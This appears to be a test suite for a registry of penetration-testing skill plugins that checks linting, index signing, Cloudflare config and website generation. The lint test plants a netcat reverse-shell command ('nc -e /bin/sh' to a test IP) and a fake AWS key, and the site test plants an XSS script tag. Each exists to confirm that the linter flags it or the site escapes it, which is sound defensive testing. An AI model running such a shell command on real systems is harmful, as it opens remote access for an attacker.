import { test, expect } from "bun:test";
import { mkdtempSync, cpSync, writeFileSync, mkdirSync, readFileSync, chmodSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { generateKeyPairSync } from "node:crypto";
import { ROOT, loadPlugins, loadConfig, sha256 } from "../tools/lib.ts";
import { lintPlugin, AUTHORISED_USE } from "../tools/lint.ts";
import { outputs, registryIndex } from "../tools/build.ts";
import { signIndex, verifyIndex } from "../tools/sign.ts";
import { buildSite } from "../tools/site.ts";

const copyRepo = () => {
  const d = mkdtempSync(join(tmpdir(), "rogue-skills-"));
  for (const f of ["rogue.registry.yaml", "plugins"]) cpSync(join(ROOT, f), join(d, f), { recursive: true });
  return d;
};
const skill = (name: string, fm: string, body: string) => `---\nname: ${name}\n${fm}\n---\n${body}`;
const GOOD_BODY = `\n# X\n\n## Authorised use\n\n${AUTHORISED_USE}\n\nBody.\n`;

test("the real repo passes lint and its generated manifests are committed and current", () => {
  for (const p of loadPlugins()) expect(lintPlugin(p)).toEqual([]);
  for (const [rel, body] of Object.entries(outputs())) expect(readFileSync(join(ROOT, rel), "utf8")).toBe(body);
});

test("lint catches spec and policy violations", () => {
  const d = copyRepo();
  const sd = join(d, "plugins/nmap/skills");
  mkdirSync(join(sd, "Bad_Name"), { recursive: true });
  writeFileSync(join(sd, "Bad_Name/SKILL.md"), skill("Bad_Name", "description: Helps.\nmetadata:\n  rogue.plugin: nmap\n  rogue.risk: intrusive\n  rogue.tools: hydra", "no preamble\nnc -e /bin/sh 198.18.0.1\nsee [x](../../secret.md)\n"));
  mkdirSync(join(sd, "nmap-xml-triage/scripts"));
  writeFileSync(join(sd, "nmap-xml-triage/scripts/run.sh"), "echo hi\n");
  chmodSync(join(sd, "nmap-xml-triage/scripts/run.sh"), 0o755);
  writeFileSync(join(sd, "nmap-xml-triage/notes.md"), "AKIAABCDEFGHIJKLMNOP and target.acme-corp.com\n");
  const msgs = lintPlugin(loadPlugins(d).find((p) => p.spec.name === "nmap")!, d).map((p) => p.message).join("\n");
  for (const want of ["lowercase letters", "say when to use", "rogue.tools lists \"hydra\"", "Authorised use", "netcat shell", "public IP 198.18.0.1",
    "link ../../secret.md", "scripts/ is not allowed", "file type .sh", "AWS access key", "domain target.acme-corp.com", "lower than its riskiest skill"]) expect(msgs).toContain(want);
});

test("plugin kinds: tool plugins need tools, standalone ones must not have them, autoInstall is passive standalone only", () => {
  const d = copyRepo();
  const set = (name: string, f: (y: string) => string) => { const p = join(d, `plugins/${name}/rogue.plugin.yaml`); writeFileSync(p, f(readFileSync(p, "utf8"))); };
  set("nmap", (y) => y.replace("kind: tool", "kind: standalone"));
  set("reporting", (y) => y.replace("kind: standalone", "kind: tool"));
  set("web-methodology", (y) => y.replace("kind: standalone", "kind: standalone\nautoInstall: true"));
  set("whatweb", (y) => y.replace("kind: tool", "kind: plugin"));
  const msg = (n: string) => lintPlugin(loadPlugins(d).find((p) => p.spec.name === n)!, d).map((p) => p.message).join("\n");
  expect(msg("nmap")).toContain("must not declare tools");
  expect(msg("reporting")).toContain("must declare at least one tool");
  expect(msg("web-methodology")).toContain("only passive standalone plugins");
  expect(msg("whatweb")).toContain("kind must be one of");
  const idx = registryIndex(loadConfig(), loadPlugins());
  expect(idx.plugins.map((p) => [p.name, p.kind, p.autoInstall])).toEqual([["burp", "tool", false], ["core", "standalone", true], ["ffuf", "tool", false], ["ghidra", "tool", false], ["nikto", "tool", false], ["nmap", "tool", false], ["nuclei", "tool", false], ["privilege-escalation", "standalone", false], ["reporting", "standalone", false], ["sqlmap", "tool", false], ["tshark", "tool", false], ["web-methodology", "standalone", false], ["whatweb", "tool", false]]);
  // Tool plugins that pair with a Rogue MCP preset install when that server is added.
  expect(Object.fromEntries(idx.plugins.filter((p) => p.mcp?.length).map((p) => [p.name, p.mcp]))).toEqual({ burp: ["burp"], ghidra: ["ghidra"] });
});

test("a valid new skill passes", () => {
  const d = copyRepo();
  mkdirSync(join(d, "plugins/core/skills/new-skill"));
  writeFileSync(join(d, "plugins/core/skills/new-skill/SKILL.md"), skill("new-skill", "description: Does a thing. Use when the operator asks for it.\nmetadata:\n  rogue.plugin: core\n  rogue.risk: passive\n  rogue.tools: \"\"", GOOD_BODY));
  expect(lintPlugin(loadPlugins(d).find((p) => p.spec.name === "core")!, d)).toEqual([]);
});

test("index lists every skill file with a matching hash, and the signature round-trips", () => {
  const idx = registryIndex(loadConfig(), loadPlugins(), "2026-12-07T00:00:00Z");
  const nmap = idx.plugins.find((p) => p.name === "nmap")!;
  expect(nmap.ref).toBe(`nmap@${nmap.version}`);
  expect(nmap.files.map((f) => f.path)).toContain("skills/nmap-nse-selection/references/nse-categories.md");
  for (const f of nmap.files) expect(sha256(readFileSync(join(ROOT, "plugins/nmap", f.path)))).toBe(f.sha256);
  const k = generateKeyPairSync("ed25519");
  const pem = k.privateKey.export({ type: "pkcs8", format: "pem" }) as string;
  const pub = k.publicKey.export({ type: "spki", format: "der" }).toString("base64");
  const bytes = Buffer.from(JSON.stringify(idx));
  const sig = JSON.stringify(signIndex(bytes, pem));
  expect(verifyIndex(bytes, sig, [pub])).toBe(true);
  expect(verifyIndex(Buffer.from(JSON.stringify({ ...idx, renames: { x: null } })), sig, [pub])).toBe(false);
  const other = generateKeyPairSync("ed25519").publicKey.export({ type: "spki", format: "der" }).toString("base64");
  expect(verifyIndex(bytes, sig, [other])).toBe(false);
});

test("cf config: assets-only Worker on a workers.dev siteUrl, no custom domain", () => {
  const d = copyRepo();
  const cfg = (url: string) => writeFileSync(join(d, "rogue.registry.yaml"), readFileSync(join(ROOT, "rogue.registry.yaml"), "utf8").replace(/siteUrl: .*/, `siteUrl: ${url}`));
  cfg("https://rogue-skills.acme.workers.dev");
  const out = outputs(d);
  expect(out["wrangler.jsonc"]).toBeUndefined();
  const cf = out["cloudflare.config.ts"]!;
  expect(cf).toContain('import { defineConfig } from "cf/config";');
  expect(cf).toContain('name: "rogue-skills",');
  expect(cf).toContain("workersDev: true,");
  expect(cf).toContain("previewUrls: false,");
  expect(cf).toContain('htmlHandling: "auto-trailing-slash",');
  expect(cf).toContain('notFoundHandling: "404-page",');
  expect(cf).not.toContain("entrypoint");
  expect(cf).not.toContain("routes");
  expect(cf).not.toContain("domains");
  expect(out["wrangler.config.ts"]).toContain('assetsDirectory: "./dist/site",');
  cfg("https://other-name.acme.workers.dev");
  expect(() => outputs(d)).toThrow("workers.dev");
  cfg("https://rogue-skills.workers.dev");
  expect(() => outputs(d)).toThrow("workers.dev");
});

test("cf config: a custom-domain siteUrl is declared on the Worker and workers.dev stays on", () => {
  const d = copyRepo();
  const yaml = readFileSync(join(ROOT, "rogue.registry.yaml"), "utf8");
  const cfg = (url: string, y = yaml) => writeFileSync(join(d, "rogue.registry.yaml"), y.replace(/siteUrl: .*/, `siteUrl: ${url}`));
  cfg("https://skills.example.com");
  const cf = outputs(d)["cloudflare.config.ts"]!;
  expect(cf).toContain('name: "rogue-skills",');
  expect(cf).toContain('domains: ["skills.example.com"],');
  expect(cf).toContain("workersDev: true,");
  expect(cf).toContain("previewUrls: false,");
  expect(cf).not.toContain("routes");
  expect(registryIndex(loadConfig(d), loadPlugins(d)).site).toBe("https://skills.example.com");
  for (const bad of ["http://skills.example.com", "https://skills.example.com/", "https://skills.example.com/rogue", "https://skills.example.com:8443", "https://Skills.example.com", "https://localhost", "https://192.0.2.10", "not a url"]) {
    cfg(bad);
    expect(() => outputs(d)).toThrow("siteUrl");
  }
  cfg("https://skills.example.com", yaml.replace(/cloudflare:\n  worker: .*\n/, ""));
  expect(() => outputs(d)).toThrow("cloudflare.worker");
});

test("website: a page per plugin and skill, install commands, escaped HTML, configurable domain", () => {
  const d = copyRepo();
  writeFileSync(join(d, "rogue.registry.yaml"), readFileSync(join(d, "rogue.registry.yaml"), "utf8").replace(/siteUrl: .*/, "siteUrl: https://rogue-skills.acme.workers.dev"));
  const sk = join(d, "plugins/core/skills/scope-check/SKILL.md");
  writeFileSync(sk, readFileSync(sk, "utf8") + "\n<script>alert(1)</script>\n");
  const out = join(d, "site");
  buildSite(out, d);
  const home = readFileSync(join(out, "index.html"), "utf8");
  expect(home).toContain('href="/plugins/nmap/"');
  expect(home).toContain('<link rel="canonical" href="https://rogue-skills.acme.workers.dev/">');
  const page = readFileSync(join(out, "skills/scope-check/index.html"), "utf8");
  expect(page).not.toContain("<script>alert(1)</script>");
  expect(page).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
  const nmap = readFileSync(join(out, "skills/nmap-xml-triage/index.html"), "utf8");
  expect(nmap).toContain("npx skills add xkaper001/rogue-skills --skill nmap-xml-triage");
  expect(nmap).toContain("/plugin install nmap@rogue");
  expect(nmap).toContain("codex plugin add nmap@rogue");
  const headers = readFileSync(join(out, "_headers"), "utf8");
  expect(headers).toMatch(/\/index\.json\n  Access-Control-Allow-Origin: \*\n  Cache-Control: public, max-age=300/);
  expect(headers).toContain("/index.json.sig\n  Access-Control-Allow-Origin: *");
  expect(headers.split("\n").every((l) => l.length <= 2000)).toBe(true);
  expect(readFileSync(join(out, "sitemap.xml"), "utf8")).toContain("https://rogue-skills.acme.workers.dev/skills/whatweb-fingerprinting/");
  expect(existsSync(join(out, "llms.txt"))).toBe(true);
});

test("a tool plugin can pair with a Rogue MCP preset; the index and site carry it", () => {
  const idx = registryIndex(loadConfig(), loadPlugins());
  expect(idx.plugins.find((p) => p.name === "burp")).toMatchObject({ mcp: ["burp"], kind: "tool" });
  expect(idx.plugins.find((p) => p.name === "nmap")).not.toHaveProperty("mcp");
  const d = copyRepo();
  const f = join(d, "plugins/reporting/rogue.plugin.yaml");
  writeFileSync(f, readFileSync(f, "utf8") + "mcp: [Burp_Suite]\n");
  const msgs = lintPlugin(loadPlugins(d).find((p) => p.spec.name === "reporting")!, d).map((p) => p.message).join("\n");
  expect(msgs).toContain("kebab-case Rogue MCP preset ids");
  expect(msgs).toContain("only tool plugins can pair");
});
